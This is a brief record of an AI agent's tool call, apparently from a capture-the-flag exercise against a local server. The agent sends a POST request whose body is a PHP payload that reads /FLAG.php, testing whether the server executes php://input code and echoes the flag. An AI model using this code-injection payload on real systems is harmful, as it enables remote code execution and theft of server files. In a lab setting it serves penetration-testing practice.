# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 检查POST响应是否执行php://input代码并回显FLAG内容","directly_call_identifier":"lfi_php_input_post","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32847","body":"\u003c?php echo file_get_contents('/FLAG.php'); ?\u003e","concurrent":5,"content-type":"application/x-www-form-urlencoded","keyword":"flag","max-body-size":4096,"method":"POST","regexp-match":"flag\\{|FLAG|\\\u003c\\?php","timeout":10}}
```

